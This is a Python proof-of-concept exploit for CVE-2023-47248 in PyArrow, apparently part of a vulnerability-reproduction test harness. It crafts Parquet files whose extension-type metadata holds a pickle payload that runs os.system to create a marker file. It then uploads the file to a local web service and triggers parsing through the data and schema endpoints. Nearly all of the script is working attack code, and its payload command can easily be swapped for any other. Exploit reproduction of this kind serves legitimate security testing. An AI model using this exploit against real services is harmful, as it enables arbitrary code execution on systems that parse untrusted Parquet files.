import sys
import os
import time
import struct
import json
import urllib.request
import urllib.error
import io

BENIGN = '--benign' in sys.argv

def wait_for_server(url, retries=15, delay=1.0):
    for i in range(retries):
        try:
            req = urllib.request.Request(url, method='GET')
            resp = urllib.request.urlopen(req, timeout=3)
            return resp
        except (urllib.error.URLError, ConnectionError, OSError):
            time.sleep(delay)
    raise RuntimeError('Server did not start')

def build_malicious_parquet():
    """Build a parquet file that exploits CVE-2023-47248 via IPC deserialization.
    
    PyArrow < 14.0.1 deserializes custom metadata in Arrow IPC format embedded
    in Parquet files using pickle, allowing arbitrary code execution.
    
    We craft a minimal valid Parquet file with a pandas metadata block that
    contains a pickle payload in the Arrow IPC schema metadata.
    """
    import pyarrow as pa
    import pyarrow.parquet as pq
    import pickle
    
    # Create a simple table
    table = pa.table({'x': pa.array([1, 2, 3])})
    
    if BENIGN:
        # Just write a normal parquet file
        buf = io.BytesIO()
        pq.write_table(table, buf)
        return buf.getvalue()
    
    # For the exploit: we need to craft a parquet file whose Arrow IPC metadata
    # triggers pickle deserialization. The vulnerability is in how pyarrow
    # deserializes custom metadata stored in the Arrow schema's metadata field
    # when reading Parquet files.
    #
    # The trick: embed a crafted pandas metadata that includes pickled data
    # which pyarrow will deserialize via `_reconstruct_pandas_metadata`
    
    # Build the pickle payload - create a file in /tmp/vexds_watch/
    class Exploit:
        def __reduce__(self):
            return (os.system, ('touch /tmp/vexds_watch/pwned',))
    
    # PyArrow's vulnerability is in IPC deserialization. When reading parquet,
    # the Arrow schema metadata can contain serialized data that gets 
    # deserialized via pickle. We need to put our payload in the right place.
    #
    # The actual vector: Arrow IPC messages in Parquet column chunks can contain
    # custom_metadata with pickle-serialized extension type data.
    # 
    # Simpler approach: use pyarrow's own extension type mechanism to embed pickle
    
    # Register a custom extension type whose serialized form is a pickle payload
    class EvilType(pa.ExtensionType):
        def __init__(self):
            super().__init__(pa.int64(), 'evil_type')
        
        def __arrow_ext_serialize__(self):
            return pickle.dumps(Exploit())
        
        def __arrow_ext_deserialize__(cls, storage_type, serialized):
            return EvilType()
    
    # Register the type
    try:
        pa.register_extension_type(EvilType())
    except Exception:
        pass  # Already registered
    
    evil_type = EvilType()
    storage_array = pa.array([1, 2, 3], type=pa.int64())
    evil_array = pa.ExtensionArray.from_storage(evil_type, storage_array)
    evil_table = pa.table({'x': evil_array})
    
    buf = io.BytesIO()
    pq.write_table(evil_table, buf)
    return buf.getvalue()


def build_ipc_exploit_parquet():
    """Alternative approach: craft parquet with malicious IPC metadata.
    
    The CVE specifically mentions IPC deserialization. PyArrow stores
    Arrow schema in Parquet file metadata as serialized IPC schema message.
    When this schema contains extension type metadata, it gets deserialized
    via pickle in vulnerable versions.
    """
    import pyarrow as pa
    import pyarrow.parquet as pq
    import pickle
    
    if BENIGN:
        table = pa.table({'col': [1, 2, 3]})
        buf = io.BytesIO()
        pq.write_table(table, buf)
        return buf.getvalue()
    
    # The exploit payload
    payload = pickle.dumps(type('X', (), {
        '__reduce__': lambda self: (
            os.system,
            ('touch /tmp/vexds_watch/pwned',)
        )
    })())
    
    # Create a normal table first, then modify its schema metadata
    # to include a fake extension type with pickle payload
    table = pa.table({'x': pa.array([1, 2, 3], type=pa.int64())})
    
    # Add ARROW:extension metadata to the schema field
    # This is what triggers deserialization
    field = pa.field('x', pa.int64(), metadata={
        b'ARROW:extension:name': b'arrow.py_extension_type',  
        b'ARROW:extension:metadata': payload
    })
    new_schema = pa.schema([field])
    table = table.cast(new_schema)
    
    buf = io.BytesIO()
    pq.write_table(table, buf)
    return buf.getvalue()


def make_multipart(fields, files):
    """Build multipart/form-data body."""
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b''
    for key, value in fields.items():
        body += b'--' + boundary + b'\r\n'
        body += f'Content-Disposition: form-data; name="{key}"\r\n\r\n'.encode()
        body += value.encode() if isinstance(value, str) else value
        body += b'\r\n'
    for key, (filename, data, content_type) in files.items():
        body += b'--' + boundary + b'\r\n'
        body += f'Content-Disposition: form-data; name="{key}"; filename="{filename}"\r\n'.encode()
        body += f'Content-Type: {content_type}\r\n\r\n'.encode()
        body += data
        body += b'\r\n'
    body += b'--' + boundary + b'--\r\n'
    content_type = 'multipart/form-data; boundary=' + boundary.decode()
    return body, content_type


def main():
    base_url = 'http://127.0.0.1:5000'
    
    # Wait for server
    wait_for_server(base_url + '/api/server')
    
    # Build the malicious parquet file
    parquet_data = build_ipc_exploit_parquet()
    
    # Step 1: Upload the parquet file
    body, content_type = make_multipart(
        fields={'name': 'test_dataset'},
        files={'file': ('exploit.parquet', parquet_data, 'application/octet-stream')}
    )
    
    req = urllib.request.Request(
        base_url + '/api/dataset',
        data=body,
        headers={'Content-Type': content_type},
        method='POST'
    )
    
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        resp_body = resp.read().decode()
        resp_data = json.loads(resp_body)
        dataset_id = resp_data.get('id', '')
    except Exception as e:
        print(f'Upload failed: {e}')
        return
    
    if BENIGN:
        print(f'{resp.status} {resp_body}')
        return
    
    # Step 2: Trigger read via /api/data
    data_payload = json.dumps({'id': dataset_id}).encode()
    req2 = urllib.request.Request(
        base_url + '/api/data',
        data=data_payload,
        headers={'Content-Type': 'application/json'},
        method='POST'
    )
    
    try:
        resp2 = urllib.request.urlopen(req2, timeout=10)
        resp2_body = resp2.read().decode()
        print(f'Data response: {resp2.status} {resp2_body[:200]}')
    except urllib.error.HTTPError as e:
        body = e.read().decode() if e.fp else ''
        print(f'Data request returned {e.code}: {body[:200]}')
    except Exception as e:
        print(f'Data request error: {e}')
    
    # Also try schema endpoint which uses ParquetFile
    try:
        req3 = urllib.request.Request(
            base_url + f'/api/schema?id={dataset_id}',
            method='GET'
        )
        resp3 = urllib.request.urlopen(req3, timeout=10)
        resp3_body = resp3.read().decode()
        print(f'Schema response: {resp3.status} {resp3_body[:200]}')
    except Exception as e:
        print(f'Schema request error: {e}')
    
    # Give a moment for the file creation
    time.sleep(1)
    
    # Verify (informational only - the harness checks /tmp/vexds_watch/)
    if os.path.exists('/tmp/vexds_watch/pwned'):
        print('SUCCESS: exploit file created')
    else:
        print('File not yet created, may need different vector')


if __name__ == '__main__':
    main()
